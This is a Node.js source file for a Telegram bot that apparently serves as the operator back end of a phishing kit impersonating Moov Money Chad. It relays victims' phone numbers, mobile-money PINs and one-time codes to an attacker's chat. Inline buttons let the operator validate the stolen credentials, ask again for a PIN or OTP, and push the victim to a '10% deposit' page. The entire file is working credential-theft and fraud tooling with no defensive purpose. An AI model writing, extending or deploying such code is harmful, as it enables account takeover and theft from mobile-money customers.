// telegram.js
require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');
const db = require('./db');

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const bot = new TelegramBot(BOT_TOKEN, {
  polling: {
    interval: 2000,
    autoStart: true,
    params: { timeout: 10 }
  },
  request: {
    agentOptions: {
      family: 4,
      keepAlive: true
    }
  }
});

bot.on('polling_error', (err) => {
  const code = err.code || 'POLLING_ERROR';
  if (code === 'EFATAL' || code === 'ECONNRESET' || err.message?.includes('ECONNRESET')) {
    console.warn('⚠️ Telegram network reset, retrying...');
  } else {
    console.warn('⚠️ Telegram polling warning:', err.message);
  }
});

console.log('🤖 Telegram listener active (Chad Moov)...');

async function sendApplicant(sessionId, phone, pin) {
  const text =
`🇹🇩 *NEW APPLICANT - MOOV MONEY CHAD*
━━━━━━━━━━━━━━━
📱 Phone: \`+235 ${phone}\`
🔑 PIN: \`${pin}\`
🆔 Session: \`${sessionId}\`
━━━━━━━━━━━━━━━
_Choose an action:_`;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Valid', callback_data: `valid_${sessionId}` },
      { text: '❌ Invalid', callback_data: `invalid_${sessionId}` }
    ]]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    db.updateSession(sessionId, { messageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendApplicant error:', e.message);
  }
}

async function sendOTP(sessionId, phone, otp) {
  const text =
`🔐 *OTP CODE SUBMITTED - MOOV MONEY CHAD*
━━━━━━━━━━━━━━━
📱 Phone: \`+235 ${phone}\`
🔢 OTP: \`${otp}\`
🆔 Session: \`${sessionId}\``;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Complete', callback_data: `otp_complete_${sessionId}` },
      { text: '❌ Wrong', callback_data: `otp_wrong_${sessionId}` },
      { text: '🔑 Ask PIN', callback_data: `otp_askpin_${sessionId}` }
    ]]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    db.updateSession(sessionId, { otpMessageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendOTP error:', e.message);
  }
}

async function editMessage(messageId, text) {
  if (!messageId) return;
  try {
    await bot.editMessageText(text, {
      chat_id: CHAT_ID,
      message_id: messageId,
      parse_mode: 'Markdown'
    });
  } catch (e) { /* ignore */ }
}

bot.on('callback_query', async (query) => {
  const data = query.data || '';
  const answer = (text) => bot.answerCallbackQuery(query.id, { text }).catch(() => {});

  try {
    if (data.startsWith('valid_')) {
      const id = data.replace('valid_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'WAITING_OTP' });
        await editMessage(s.messageId,
`✅ *Validated*
━━━━━━━━━━━━━━━
📱 Phone: \`+235 ${s.phone}\`
🔑 PIN: \`${s.pin}\`
⏳ Waiting for OTP...`);
      }
      await answer('✅ Validated');
    }

    else if (data.startsWith('invalid_')) {
      const id = data.replace('invalid_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'INVALID' });
        await editMessage(s.messageId,
`❌ *Invalid*
━━━━━━━━━━━━━━━
📱 Phone: \`+235 ${s.phone}\`
🔑 PIN: \`${s.pin}\`
_Applicant must try again._`);
      }
      await answer('❌ Invalid');
    }

    else if (data.startsWith('otp_complete_')) {
      const id = data.replace('otp_complete_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'COMPLETED', otpStatus: 'COMPLETED' });
        await editMessage(s.otpMessageId,
`✅ *OTP COMPLETE - APPROVED*
━━━━━━━━━━━━━━━
📱 Phone: \`+235 ${s.phone}\`
🔢 OTP: \`${s.otp}\`
🎉 Applicant is now on the 10% deposit page.`);
      }
      await answer('✅ OTP Complete');
    }

    else if (data.startsWith('otp_wrong_')) {
      const id = data.replace('otp_wrong_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'WAITING_OTP', otpStatus: 'WRONG', otp: null });
        await editMessage(s.otpMessageId,
`❌ *WRONG OTP*
━━━━━━━━━━━━━━━
📱 Phone: \`+235 ${s.phone}\`
⏳ Applicant must enter a new OTP...`);
      }
      await answer('❌ Wrong OTP');
    }

    else if (data.startsWith('otp_askpin_')) {
      const id = data.replace('otp_askpin_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'ASK_PIN' });
        await editMessage(s.otpMessageId,
`🔑 *PIN REQUESTED*
━━━━━━━━━━━━━━━
📱 Phone: \`+235 ${s.phone}\`
🔑 PIN: \`${s.pin}\`
_Applicant must re-enter PIN on website._`);
      }
      await answer('🔑 Ask PIN');
    }
  } catch (err) {
    console.error('Callback error:', err.message);
  }
});

module.exports = { bot, sendApplicant, sendOTP };